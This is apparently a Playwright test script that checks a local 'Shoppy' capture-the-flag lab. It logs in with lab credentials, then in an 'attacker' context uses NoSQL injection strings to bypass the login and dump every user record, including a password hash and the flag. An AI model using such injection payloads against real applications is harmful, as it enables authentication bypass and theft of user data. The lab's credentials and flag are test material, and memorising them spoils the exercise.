const assert = require('node:assert/strict');
const fs = require('node:fs');
const { chromium } = require('playwright');

const baseUrl = (process.env.SHOPPY_URL || 'http://127.0.0.1:18080').replace(/\/$/, '');
const expectedFlag = JSON.parse(fs.readFileSync('labs/shoppy/flags/manifest.json', 'utf8')).flags[0].value;

async function downloadExport(page) {
  const downloadPromise = page.waitForEvent('download');
  await page.getByRole('link', { name: /Download export/ }).click();
  const download = await downloadPromise;
  const filePath = await download.path();
  assert.ok(filePath, 'browser did not produce an export download');
  return JSON.parse(fs.readFileSync(filePath, 'utf8'));
}

async function login(page, username, password) {
  await page.goto(baseUrl + '/login');
  await page.screenshot({ path: 'artifacts/shoppy-login.png', fullPage: true });
  await page.getByLabel('Username').fill(username);
  await page.getByLabel('Password').fill(password);
  await page.getByRole('button', { name: 'Log In' }).click();
  await page.waitForURL('**/admin');
  await page.getByRole('heading', { name: 'Products of Shoppy App' }).waitFor();
  await page.screenshot({ path: 'artifacts/shoppy-admin.png', fullPage: true });
}

async function search(page, username) {
  await page.getByRole('link', { name: /Search for users/ }).click();
  await page.getByLabel('Username').fill(username);
  await page.getByLabel('Username').press('Enter');
  await page.getByRole('link', { name: /Download export/ }).waitFor();
  await page.screenshot({ path: 'artifacts/shoppy-search.png', fullPage: true });
}

(async () => {
  const browser = await chromium.launch({ headless: true });
  try {
    fs.mkdirSync('artifacts', { recursive: true });
    const publicContext = await browser.newContext();
    const publicPage = await publicContext.newPage();
    await publicPage.goto(baseUrl + '/');
    assert.equal(await publicPage.title(), 'Shoppy Wait Page');
    assert.equal(await publicPage.evaluate(() => window.jQuery.fn.jquery), '1.10.2');
    assert.equal(await publicPage.evaluate(() => typeof window.jQuery.fn.parallax), 'function');
    assert.equal(await publicPage.evaluate(() => typeof window.jQuery.fn.countdown), 'function');
    assert.equal(await publicPage.evaluate(() => Boolean(window.jQuery('#scene').data('api'))), true);
    assert.equal(await publicPage.locator('#scene > .layer').count(), 4);
    await publicPage.locator('#countdown > div').first().waitFor();
    await publicPage.locator('.preloader').waitFor({ state: 'hidden' });
    assert.equal(await publicPage.locator('#countdown > div').count(), 4);
    assert.equal(await publicPage.getByText('Shoppy beta coming soon ! Stay tuned for beta access !').count(), 1);
    assert.equal(await publicPage.locator('form').count(), 0);
    await publicPage.screenshot({ path: 'artifacts/shoppy-home.png', fullPage: true });
    await publicContext.close();

    const normalContext = await browser.newContext({ acceptDownloads: true });
    const normalPage = await normalContext.newPage();
    await login(normalPage, 'josh', 'remembermethisway');
    for (const product of ['PC', 'Smartphone', 'Backpack', 'Jacket', 'Ventilator', 'Controller']) {
      await normalPage.getByRole('row').filter({ hasText: product }).waitFor();
    }
    await search(normalPage, 'admin');
    const adminRecords = await downloadExport(normalPage);
    assert.equal(adminRecords.length, 1);
    assert.equal(adminRecords[0].username, 'admin');
    assert.equal(adminRecords[0]._id, '62db0e93d6d6a999a66ee67a');
    assert.equal(adminRecords[0].password, '23c6877d9e2b564ef8b32c3a23de27b2');
    await normalContext.close();

    const attackerContext = await browser.newContext({ acceptDownloads: true });
    const attackerPage = await attackerContext.newPage();
    await login(attackerPage, "admin' || 'a'=='a", 'invalid-password');
    await search(attackerPage, "' || '1'=='1");
    const allRecords = await downloadExport(attackerPage);
    assert.equal(allRecords.length, 2);
    const josh = allRecords.find((record) => record.username === 'josh');
    assert.ok(josh, 'josh record missing from injected search');
    assert.ok(josh.notes.includes(expectedFlag), 'TTP Web Flag missing from exported josh record');
    await attackerContext.close();

    process.stdout.write('ALL_SHOPPY_BROWSER_TESTS_PASSED\n');
  } finally {
    await browser.close();
  }
})().catch((error) => {
  console.error(error);
  process.exit(1);
});
